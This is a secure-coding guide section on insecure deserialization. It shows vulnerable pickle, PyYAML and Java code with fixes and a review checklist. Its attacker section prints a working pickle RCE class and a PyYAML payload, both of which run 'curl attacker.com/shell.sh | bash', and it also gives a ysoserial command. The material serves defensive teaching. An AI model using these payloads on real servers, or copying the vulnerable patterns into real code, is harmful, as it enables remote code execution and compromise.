# 9. INSECURE DESERIALIZATION

**OWASP Category:** A08:2021 — Software and Data Integrity Failures
**PortSwigger Lab:** Insecure deserialization
**CWE:** CWE-502

---

## The Vulnerable Code

```python
# VULNERABLE — Python pickle deserialization of untrusted data
# views.py

import pickle
import base64
from django.http import JsonResponse

def load_session(request):
    # User-controlled cookie contains serialized data
    session_data = request.COOKIES.get('session_data', '')

    # Problem: pickle.loads() executes arbitrary code
    # during deserialization
    data = pickle.loads(base64.b64decode(session_data))

    return JsonResponse({'user': data.get('username')})
```

```java
// VULNERABLE — Java ObjectInputStream from untrusted source
import java.io.*;

public class SessionHandler {
    public Object loadSession(byte[] data) throws Exception {
        ByteArrayInputStream bais = new ByteArrayInputStream(data);
        ObjectInputStream ois = new ObjectInputStream(bais);

        // readObject() can trigger gadget chains → RCE
        return ois.readObject();
    }
}
```

```python
# VULNERABLE — PyYAML unsafe load
import yaml

def parse_config(request):
    user_yaml = request.body.decode('utf-8')

    # yaml.load() without Loader can execute arbitrary Python
    data = yaml.load(user_yaml)  # VULNERABLE
    return JsonResponse(data)
```

**What an attacker does:**

```python
# Python pickle RCE exploit
import pickle
import base64
import os

class Exploit:
    def __reduce__(self):
        # __reduce__ is called during deserialization
        # It returns a callable and its arguments
        return (os.system, ('curl attacker.com/shell.sh | bash',))

payload = base64.b64encode(pickle.dumps(Exploit()))
# Set this as session_data cookie
# Server deserializes → executes the command

# PyYAML RCE payload:
# !!python/object/apply:os.system ['curl attacker.com/shell.sh|bash']
```

```java
// Java deserialization — attacker sends crafted serialized object
// with gadget chain (e.g., Apache Commons Collections)
// Tools: ysoserial generates payloads automatically
// java -jar ysoserial.jar CommonsCollections5 'whoami' | base64
```

---

## Fix — Never Deserialize Untrusted Data

```python
# FIXED — Use JSON instead of pickle for data interchange

import json
import hmac
import hashlib
from django.conf import settings

def create_session_token(data):
    """Create a signed JSON token — no arbitrary code execution."""
    payload = json.dumps(data, sort_keys=True)
    signature = hmac.new(
        settings.SECRET_KEY.encode(),
        payload.encode(),
        hashlib.sha256
    ).hexdigest()
    return base64.b64encode(
        f"{payload}|{signature}".encode()
    ).decode()

def load_session(request):
    token = request.COOKIES.get('session_data', '')

    try:
        decoded = base64.b64decode(token).decode()
        payload, signature = decoded.rsplit('|', 1)

        # Verify signature
        expected = hmac.new(
            settings.SECRET_KEY.encode(),
            payload.encode(),
            hashlib.sha256
        ).hexdigest()

        if not hmac.compare_digest(signature, expected):
            return JsonResponse({'error': 'Tampered'}, status=403)

        data = json.loads(payload)  # JSON — no code execution
        return JsonResponse({'user': data.get('username')})

    except Exception:
        return JsonResponse({'error': 'Invalid session'}, status=400)
```

```python
# FIXED — PyYAML safe load
import yaml

data = yaml.safe_load(user_yaml)  # Only allows basic types
# safe_load blocks: !!python/object, !!python/apply, etc.
```

```java
// FIXED — Java: Use allowlist-based deserialization filter
ObjectInputStream ois = new ObjectInputStream(bais) {
    @Override
    protected Class<?> resolveClass(ObjectStreamClass desc)
            throws IOException, ClassNotFoundException {

        // Only allow specific safe classes
        Set<String> allowedClasses = Set.of(
            "com.example.SafeDTO",
            "java.lang.String",
            "java.util.HashMap"
        );

        if (!allowedClasses.contains(desc.getName())) {
            throw new InvalidClassException(
                "Blocked deserialization of: " + desc.getName()
            );
        }

        return super.resolveClass(desc);
    }
};
```

**Source Code Review Checklist for Insecure Deserialization:**

```
☐ Search for pickle.loads(), pickle.load() with untrusted input
☐ Search for yaml.load() without Loader=yaml.SafeLoader
☐ Search for ObjectInputStream.readObject() in Java
☐ Search for unserialize() in PHP
☐ Search for Marshal.load() in Ruby
☐ Check if serialized data comes from cookies, headers, or user input
☐ Verify JSON is used instead of binary serialization where possible
☐ Check for integrity verification (HMAC) before deserialization
```
